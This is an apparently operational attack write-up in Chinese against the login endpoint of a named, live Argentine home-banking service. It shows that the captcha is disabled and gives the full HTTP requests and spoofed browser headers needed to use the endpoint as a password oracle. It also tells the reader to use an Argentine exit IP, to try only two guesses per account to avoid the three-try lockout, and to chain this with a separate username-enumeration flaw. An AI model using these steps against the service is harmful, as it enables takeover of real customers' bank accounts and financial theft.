# hb3 /api/usuarios/autenticacion/login —— 无验证码登录 + 口令 oracle

## 结论
hb3（RedLink Home Banking 3）登录前置的 reCAPTCHA v3 分数闸门**不在登录路径上**：
- 服务端公开配置 `reCAPTCHAv3_switch_Login=false`
- 生产前端 bundle 中 recaptcha 出现 0 次（main-2OV2M7PZ.js 及 chunk-Z7HS5FIC/NEJDFSXA/QUGYFBGR/QIGZ3IQX.js、polyfills 均无），页面加载后 `window.grecaptcha=undefined`、无 recaptcha iframe
- 登录接口直接接受 `{"nombreUsuario","clave","token":"","recaptchaAction":""}` 并进入凭据比对

因此登录接口是一个**在线可判别的口令 oracle**：错误口令 401 固定业务码，正确口令 200 + 响应头 JWT。真实用户与虚构用户的错误响应**逐字节相同**，所以它**不是**用户名枚举器，只能拿来做「已有用户名 → 口令验证」。

## 前置条件
- 出口需为阿根廷 IP（实测 200.80.186.108 可用）
- 必须携带浏览器一致性头，缺头容易直接 401（非业务 401）：
  - `Sec-Ch-Ua` / `Sec-Ch-Ua-Mobile` / `Sec-Ch-Ua-Platform` / `Sec-Fetch-Mode: cors` / `Sec-Fetch-Site: same-origin` / `Sec-Fetch-Dest: empty`
  - `X-Request-Id`: uuid4
  - `X-Device-Fingerprint`: 任意 32 位 hex
  - `X-Fiid: 0903`
  - `X-Channel-Id: HB3DE`
  - `X-Tracking-Id: hb-auth-login`
  - `X-Browser: Chrome` / `X-Os: Windows` / `X-Os-Version: 10`
  - `X-Timestamp`: epoch 毫秒
  - `X-Client-IP: 1.1.1.1`
  - `X-App-Version: 0.2.2`
- 已有一个真实登录用户名（来自别处枚举/泄露；本接口自身不提供）

## 步骤 1：读公开配置，确认开关与锁定阈值
```http
GET /api/usuarios/config HTTP/1.1
Host: hb3.redlink.com.ar
Sec-Ch-Ua: "Not:A-Brand";v="24", "Chromium";v="130", "Google Chrome";v="130"
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
X-Fiid: 0903
X-Channel-Id: HB3DE
X-Tracking-Id: hb-auth-login
X-Device-Fingerprint: a547a120bc9535eca6487655d50d331b
X-App-Version: 0.2.2
Accept: application/json
```
预期：`200 OK`，约 58KB，config 数组 523 键，关键项：
- `reCAPTCHAv3_switch_Login=false`
- `cantIntentosErroneosPermitidosLogin=3`
- `cantIntentosErroneosLoginExpiracion=3`

## 步骤 2：无 captcha token 打登录
```http
POST /api/usuarios/autenticacion/login HTTP/1.1
Host: hb3.redlink.com.ar
Content-Type: application/json; charset=utf8
Origin: https://hb3.redlink.com.ar
Referer: https://hb3.redlink.com.ar/bancomasventas/hb/auth/login
Sec-Ch-Ua: "Not:A-Brand";v="24", "Chromium";v="130", "Google Chrome";v="130"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Sec-Fetch-Dest: empty
X-Request-Id: <uuid4>
X-Device-Fingerprint: db5383c63516498889166e834b904914
X-Fiid: 0903
X-Channel-Id: HB3DE
X-Tracking-Id: hb-auth-login
X-Browser: Chrome
X-Os: Windows
X-Os-Version: 10
X-Timestamp: <epoch_ms>
X-Client-IP: 1.1.1.1
X-App-Version: 0.2.2

{"nombreUsuario":"<USER>","clave":"<PASS>","token":"","recaptchaAction":""}
```

## 判据
| 响应 | 含义 |
|---|---|
| `401` / 148B / `{"code":"USR_ACT016_ERROR_ALIAS","message":"El usuario y/o contraseña no son correctos...","visible":true}` | 口令错（与用户不存在响应逐字节相同） |
| `200` + 响应头 `Authorization: Bearer eyJ...` + body `{"usuarioId":"...","activo":false}` | 口令正确，拿到可用 JWT（activo=false 也可用于同主机部分 API） |
| 任何 captcha/recaptcha 相关错误码 | 该实例开关已改，本条不适用 |

## 纪律 / 失败原因
- **单账号累计 3 次错误口令即锁定**（`cantIntentosErroneosPermitidosLogin=3`），因此对每个目标用户名最多试 2 个 top 候选；不要跑字典。
- 出口非阿根廷 IP → 可能被 CDN/地域策略拦截，表现为非 148B 的错误页；换阿根廷出口重试。
- 缺浏览器一致性头 → 401 但响应体不是 USR_ACT016_ERROR_ALIAS（注意区分真假 401）。
- 不要用此端点枚举用户名：真实/虚构用户响应同构。
- 不要与「迁移别名接口越权」（CUIT→usuario 枚举）混淆：那个负责**拿到用户名**，本条负责**验证口令**，两者组合才是完整链。